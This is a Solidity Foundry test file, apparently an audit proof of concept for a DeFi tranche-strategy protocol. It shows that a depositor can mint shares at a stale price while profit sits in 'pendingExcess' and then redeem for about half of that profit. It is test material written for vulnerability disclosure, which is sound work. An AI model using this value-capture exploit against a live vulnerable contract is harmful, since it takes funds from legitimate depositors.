// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {TokenizedStrategy} from "@tokenized-strategy/TokenizedStrategy.sol";

import {TrancheController} from "../../../src/TrancheController.sol";
import {TrancheStrategy} from "../../../src/TrancheStrategy.sol";
import {Hook} from "../../../src/Hook.sol";
import {Authorizer} from "../../../src/periphery/Authorizer.sol";
import {ITrancheStrategy} from "../../../src/interfaces/ITrancheStrategy.sol";
import {MockFactory} from "../../../src/test/mocks/MockFactory.sol";

contract MintableAsset is ERC20 {
    constructor() ERC20("Mock USD", "mUSD") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract MockMainVault {
    using SafeERC20 for IERC20;
    using Math for uint256;

    IERC20 public immutable assetToken;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(address asset_) {
        assetToken = IERC20(asset_);
    }

    function asset() external view returns (address) {
        return address(assetToken);
    }

    function totalAssets() public view returns (uint256) {
        return assetToken.balanceOf(address(this));
    }

    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 supply = totalSupply;
        return supply == 0 ? shares : shares.mulDiv(totalAssets(), supply, Math.Rounding.Down);
    }

    function previewWithdraw(uint256 assets) external view returns (uint256) {
        uint256 supply = totalSupply;
        uint256 total = totalAssets();
        return supply == 0 || total == 0 ? assets : assets.mulDiv(supply, total, Math.Rounding.Up);
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf[owner];
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        uint256 totalBefore = totalAssets();
        uint256 supply = totalSupply;
        shares = supply == 0 || totalBefore == 0
            ? assets
            : assets.mulDiv(supply, totalBefore, Math.Rounding.Down);
        require(shares != 0, "ZERO_SHARES");

        assetToken.safeTransferFrom(msg.sender, address(this), assets);
        totalSupply = supply + shares;
        balanceOf[receiver] += shares;
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(owner == msg.sender, "owner");
        assets = convertToAssets(shares);
        balanceOf[owner] -= shares;
        totalSupply -= shares;
        assetToken.safeTransfer(receiver, assets);
    }
}

contract ED001PendingExcessPoC is Test {
    uint256 internal constant INITIAL_DEPOSIT = 100e18;
    uint256 internal constant STAGED_PROFIT = 100e18;
    address internal constant GOVERNANCE = address(0xA1);
    address internal constant MANAGEMENT = address(0xA3);
    address internal constant KEEPER = address(0xA2);
    address internal constant ALICE = address(0xB1);
    address internal constant BOB = address(0xB2);
    address internal constant TOKENIZED_STRATEGY_ADDRESS = 0x2e234DAe75C793f67A35089C9d99245E1C58470b;

    MintableAsset internal asset;
    MockMainVault internal mainVault;
    Authorizer internal authorizer;
    TrancheController internal controller;
    Hook internal hook;
    TrancheStrategy internal aTranche;

    function setUp() public {
        asset = new MintableAsset();
        new MockFactory();
        mainVault = new MockMainVault(address(asset));

        MockFactory factory = new MockFactory();
        TokenizedStrategy tokenizedStrategyImplementation = new TokenizedStrategy(address(factory));
        vm.etch(TOKENIZED_STRATEGY_ADDRESS, address(tokenizedStrategyImplementation).code);

        authorizer = new Authorizer(GOVERNANCE, MANAGEMENT);
        controller = new TrancheController(address(asset), address(mainVault), address(authorizer));
        hook = new Hook(address(authorizer), address(controller));

        bytes32 keeperRole = authorizer.KEEPER_ROLE();
        vm.prank(MANAGEMENT);
        authorizer.grantRole(keeperRole, KEEPER);

        aTranche = new TrancheStrategy(address(asset), "Tranche A", address(controller), address(hook), GOVERNANCE);

        vm.prank(GOVERNANCE);
        controller.registerTranche(address(aTranche), 0, 10_000);

        vm.startPrank(MANAGEMENT);
        hook.setDepositLimit(address(aTranche), type(uint256).max);
        hook.setDepositRateLimit(address(aTranche), type(uint128).max);
        hook.setWithdrawRateLimit(address(aTranche), type(uint128).max);
        hook.setDepositLimit(address(mainVault), type(uint256).max);
        hook.setDepositRateLimit(address(mainVault), type(uint128).max);
        hook.setWithdrawRateLimit(address(mainVault), type(uint128).max);
        vm.stopPrank();

        ITrancheStrategy tranche = ITrancheStrategy(address(aTranche));
        tranche.setProfitMaxUnlockTime(0);
        tranche.setPerformanceFee(0);
        tranche.setKeeper(KEEPER);
        tranche.setOpen(true);
        tranche.setProfitLimitRatio(type(uint16).max);
        tranche.setLossLimitRatio(9_999);
    }

    function test_exploit_ED_001_depositCapturesPendingExcess() public {
        _depositA(ALICE, INITIAL_DEPOSIT);
        asset.mint(address(mainVault), STAGED_PROFIT);

        vm.prank(KEEPER);
        controller.settle();

        assertEq(controller.pendingExcess(address(aTranche)), STAGED_PROFIT, "profit staged outside live NAV");
        assertEq(ITrancheStrategy(address(aTranche)).totalAssets(), INITIAL_DEPOSIT, "stale totalAssets");

        uint256 bobShares = _depositA(BOB, INITIAL_DEPOSIT);
        assertEq(bobShares, INITIAL_DEPOSIT, "bob minted at stale one-to-one price");

        ITrancheStrategy(address(aTranche)).setDoHealthCheck(false);
        vm.prank(KEEPER);
        ITrancheStrategy(address(aTranche)).report();

        vm.prank(BOB);
        uint256 redeemed = ITrancheStrategy(address(aTranche)).redeem(bobShares, BOB, BOB);

        assertApproxEqAbs(redeemed, 150e18, 1e15, "bob captured half of pending profit");
        assertGt(asset.balanceOf(BOB), INITIAL_DEPOSIT, "bob profits from pre-existing pendingExcess");
    }

    function _depositA(address user, uint256 amount) internal returns (uint256 shares) {
        asset.mint(user, amount);
        vm.startPrank(user);
        asset.approve(address(aTranche), amount);
        shares = ITrancheStrategy(address(aTranche)).deposit(amount, user);
        vm.stopPrank();
    }
}
